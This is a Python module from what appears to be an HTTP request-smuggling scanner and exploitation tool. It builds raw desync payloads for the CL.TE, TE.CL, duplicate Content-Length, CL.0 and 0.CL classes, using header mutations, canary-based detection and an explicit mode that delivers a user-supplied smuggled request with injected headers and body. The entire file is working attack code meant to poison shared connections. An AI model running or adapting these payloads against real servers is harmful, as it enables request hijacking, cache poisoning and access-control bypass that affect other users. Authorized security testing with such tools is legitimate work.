"""HTTP/1.x request-smuggling technique builders (classes A-E).

A Probe bundles the bytes to send with how to judge the result:
  - kind="timing": send on a fresh socket; a *stall* (timed_out) relative to a
    baseline means one hop honoured a framing header the other ignored.
  - kind="differential": send a poisoning request then a benign victim request
    on the SAME socket (sticky); a poisoned victim response confirms smuggling.

Classes
  CL.TE / TE.CL : classic desync (timing + differential)
  TE.TE         : the TE-mutation sweep layered onto CL.TE/TE.CL probes (level 2)
  CL.CL         : duplicate Content-Length (differential)
  CL.0 / 0.CL   : body ignored by one hop (differential, needs sticky)
"""
from __future__ import annotations

from dataclasses import dataclass, field

from .core import CRLF, RequestSpec, Target
from .mutations import CL_MUTATIONS, TE_MUTATIONS, TEMutation


# --------------------------------------------------------------------------- #
@dataclass
class BuildCtx:
    target: Target
    outer_method: str = "POST"
    outer_headers: list[tuple[str, str]] = field(default_factory=list)
    smuggle_method: str = "GET"
    smuggle_path: str = "/"
    smuggle_headers: list[tuple[str, str]] = field(default_factory=list)
    smuggle_body: bytes = b""
    smuggle_host: str = ""  # Host for the smuggled request (from -x URL); "" = target
    inject_headers: list[tuple[str, str]] = field(default_factory=list)  # payload hdrs
    inject_content: bytes | None = None  # payload body for the smuggled request
    canary: str = "smugit"

    @property
    def host(self) -> str:
        return self.target.host_header

    @property
    def shost(self) -> str:
        """Host header to put on the *smuggled* request."""
        return self.smuggle_host or self.target.host_header

    @property
    def path(self) -> str:
        return self.target.path


@dataclass
class Probe:
    name: str
    cls: str
    level: int
    kind: str  # "timing" | "differential" | "info"
    primary: bytes
    victim: bytes | None = None
    needs_sticky: bool = False
    mutation_key: str | None = None
    description: str = ""
    pause_after: int | None = None  # byte offset to split the send at
    pause_secs: float = 0.0         # how long to pause mid-send
    meta: dict = field(default_factory=dict)


# --------------------------------------------------------------------------- #
def _raw(method: str, path: str, host: str, raw_lines: list[bytes],
         body: bytes, add_host: bool = True,
         extra_headers: list[tuple[str, str]] | None = None) -> bytes:
    return RequestSpec(
        method=method, path=path, host_header=host,
        headers=extra_headers or [], raw_header_lines=raw_lines,
        body=body, add_host=add_host,
    ).build()


def _smuggled_prefix(ctx: BuildCtx, victim_cl: int | None = None) -> bytes:
    """Build the smuggled request.

    For detection (victim_cl=None) we smuggle a *complete* request to the canary
    path with Content-Length: 0, so the back-end processes it and its response is
    delivered to the next (victim) request on the socket -> the canary reflects.

    For an explicit exploit (victim_cl set) we smuggle a request whose
    Content-Length swallows the victim's start-line instead.
    """
    path = f"/{ctx.canary}" if victim_cl is None else ctx.smuggle_path
    lines = [f"{ctx.smuggle_method} {path} HTTP/1.1".encode()]
    if not any(n.lower() == "host" for n, _ in ctx.smuggle_headers):
        lines.append(f"Host: {ctx.shost}".encode())  # only if the user didn't give one
    for n, v in ctx.smuggle_headers:
        lines.append(f"{n}: {v}".encode())
    if victim_cl is None:
        lines.append(b"Content-Length: 0")
        lines.append(b"")
        return CRLF.join(lines) + CRLF
    lines.append(f"Content-Length: {victim_cl}".encode())
    lines.append(b"")
    return CRLF.join(lines) + CRLF + ctx.smuggle_body


def smuggled_request(ctx: BuildCtx) -> bytes:
    """The user's *actual* smuggled request (from -x / --xm / --xh / --xd),
    self-framed so the back-end processes it and emits its own response.

    This is what the `smug` command delivers: an explicit request to the real
    target path/host, not the canary-reflection probe used for detection.
    """
    all_headers = list(ctx.smuggle_headers) + list(ctx.inject_headers)

    def have(key: str) -> bool:
        return any(n.lower() == key for n, _ in all_headers)

    lines = [f"{ctx.smuggle_method} {ctx.smuggle_path} HTTP/1.1".encode()]
    if not have("host"):
        lines.append(f"Host: {ctx.shost}".encode())
    for n, v in all_headers:                 # --xh ... then injected payload hdrs
        lines.append(f"{n}: {v}".encode())
    # --inject-content is the payload body; else fall back to --xd / none.
    body = ctx.inject_content if ctx.inject_content is not None else ctx.smuggle_body
    # Give it correct framing unless the user supplied their own.
    if not have("content-length") and not have("transfer-encoding"):
        lines.append(f"Content-Length: {len(body)}".encode())
    lines.append(b"")
    return CRLF.join(lines) + CRLF + body


def _victim(ctx: BuildCtx) -> bytes:
    """A benign follow-up request used to observe poisoning."""
    return _raw("GET", ctx.path, ctx.host, [], b"")


# --------------------------------------------------------------------------- #
# CL.TE  /  TE.CL  timing probes
# --------------------------------------------------------------------------- #
def clte_timing(ctx: BuildCtx, te: TEMutation, level: int) -> Probe:
    # Front-end uses CL (=4 -> forwards "1\r\nZ"), back-end honours TE and stalls
    # waiting for the chunk terminator.
    body = b"1\r\nZ\r\nQ"
    raw_lines = [b"Content-Length: 4", *te.lines]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, body,
                   extra_headers=ctx.outer_headers)
    return Probe(
        name=f"CL.TE timing [{te.label}]", cls="CL.TE", level=level, kind="timing",
        primary=primary, mutation_key=te.key,
        description="back-end stalls on chunk terminator if it honours TE",
    )


def tecl_timing(ctx: BuildCtx, te: TEMutation, level: int) -> Probe:
    # Front-end honours TE (reads "0\r\n\r\n" and stops), back-end uses CL(=6)
    # and stalls waiting for the 6th byte.
    body = b"0\r\n\r\nX"
    raw_lines = [*te.lines, b"Content-Length: 6"]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, body,
                   extra_headers=ctx.outer_headers)
    return Probe(
        name=f"TE.CL timing [{te.label}]", cls="TE.CL", level=level, kind="timing",
        primary=primary, mutation_key=te.key,
        description="back-end stalls waiting for Content-Length bytes",
    )


# --------------------------------------------------------------------------- #
# CL.TE / TE.CL differential confirmation (sticky)
# --------------------------------------------------------------------------- #
def clte_differential(ctx: BuildCtx, te: TEMutation, level: int,
                      smuggled: bytes | None = None) -> Probe:
    prefix = smuggled if smuggled is not None else _smuggled_prefix(ctx)
    body = b"0\r\n\r\n" + prefix
    raw_lines = [f"Content-Length: {len(body)}".encode(), *te.lines]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, body,
                   extra_headers=ctx.outer_headers)
    return Probe(
        name=f"CL.TE confirm [{te.label}]", cls="CL.TE", level=level,
        kind="differential", primary=primary, victim=_victim(ctx),
        needs_sticky=True, mutation_key=te.key,
        description="smuggled prefix poisons the next request on this socket",
    )


def tecl_differential(ctx: BuildCtx, te: TEMutation, level: int,
                      smuggled: bytes | None = None) -> Probe:
    prefix = smuggled if smuggled is not None else _smuggled_prefix(ctx)
    inner = f"{len(prefix):x}".encode() + CRLF + prefix + CRLF + b"0" + CRLF + CRLF
    raw_lines = [*te.lines, f"Content-Length: {len(str(len(prefix))) + 2}".encode()]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, inner,
                   extra_headers=ctx.outer_headers)
    return Probe(
        name=f"TE.CL confirm [{te.label}]", cls="TE.CL", level=level,
        kind="differential", primary=primary, victim=_victim(ctx),
        needs_sticky=True, mutation_key=te.key,
        description="front-end TE / back-end CL: chunk body smuggles a request",
    )


# --------------------------------------------------------------------------- #
# CL.CL  (duplicate Content-Length)
# --------------------------------------------------------------------------- #
def clcl_differential(ctx: BuildCtx, level: int,
                      smuggled: bytes | None = None) -> Probe:
    prefix = smuggled if smuggled is not None else _smuggled_prefix(ctx)
    body = prefix
    raw_lines = [f"Content-Length: {len(body)}".encode(),
                 f"Content-Length: {len(body) + 20}".encode()]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, body,
                   extra_headers=ctx.outer_headers)
    return Probe(
        name="CL.CL confirm (duplicate Content-Length)", cls="CL.CL", level=level,
        kind="differential", primary=primary, victim=_victim(ctx),
        needs_sticky=True, mutation_key="cl.dup_diff",
        description="two Content-Length values parsed differently per hop",
    )


# --------------------------------------------------------------------------- #
# CL.0  /  0.CL  (one hop ignores the body)
# --------------------------------------------------------------------------- #
def cl0_differential(ctx: BuildCtx, level: int,
                     smuggled: bytes | None = None) -> Probe:
    # Back-end treats CL as 0 for this endpoint (e.g. GET to static handler):
    # the body is seen as the start of the next request on the socket.
    smug = smuggled if smuggled is not None else _raw(
        ctx.smuggle_method, ctx.smuggle_path, ctx.shost,
        [b"Content-Length: 30"], ctx.smuggle_body)
    raw_lines = [f"Content-Length: {len(smug)}".encode()]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, smug,
                   extra_headers=ctx.outer_headers)
    return Probe(
        name="CL.0 confirm", cls="CL.0", level=level, kind="differential",
        primary=primary, victim=_victim(ctx), needs_sticky=True,
        description="back-end ignores the body for this endpoint (CL treated as 0)",
    )


def zerocl_differential(ctx: BuildCtx, level: int,
                        smuggled: bytes | None = None) -> Probe:
    # Front-end treats CL as 0; back-end reads the body as a second request.
    smug = smuggled if smuggled is not None else _raw(
        ctx.smuggle_method, ctx.smuggle_path, ctx.shost, [], b"")
    raw_lines = [f"Content-Length: {len(smug)}".encode()]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, smug,
                   extra_headers=ctx.outer_headers)
    return Probe(
        name="0.CL confirm", cls="0.CL", level=level, kind="differential",
        primary=primary, victim=_victim(ctx), needs_sticky=True,
        description="front-end ignores the body; back-end reads it as a request",
    )


# --------------------------------------------------------------------------- #
# Aggregator
# --------------------------------------------------------------------------- #
def build_h1_probes(ctx: BuildCtx, level: int, confirm: bool,
                    only: set[str] | None = None) -> list[Probe]:
    """Produce the HTTP/1 probe set for the requested level.

    level 1 : PRIMARY detection - next-request pollution (differential) for both
              CL.TE and TE.CL. This actually confirms a desync on a kept-alive
              connection and names the direction that works.
    level 2 : + full TE/CL/chunk/line-ending mutation sweep (the TE.TE fuzz) on
              the differential probes, + timing stalls as a *supplementary*
              signal (never a standalone vuln).
    level 3 : + CL.CL / CL.0 / 0.CL (sticky) + advanced + CVE registry.
    confirm : force the timing + extra-class probes regardless of level.
    """
    te_set = [m for m in TE_MUTATIONS if m.key == "te.plain"] if level < 2 else TE_MUTATIONS
    probes: list[Probe] = []

    # PRIMARY: differential pollution for both directions, at every level.
    for te in te_set:
        lvl = 1 if te.key == "te.plain" else 2
        probes.append(clte_differential(ctx, te, level=lvl))
        probes.append(tecl_differential(ctx, te, level=lvl))

    # (Timing-stall probes removed: a lone TE-honouring back-end stalls without a
    # real two-hop desync, so timing was noisy AND slow. Detection is now the
    # deterministic early-read + positional differential only.)

    if level >= 3 or confirm:
        probes.append(clcl_differential(ctx, level=3))
        probes.append(cl0_differential(ctx, level=3))
        probes.append(zerocl_differential(ctx, level=3))

    if only:
        probes = [p for p in probes if p.cls in only]
    return probes
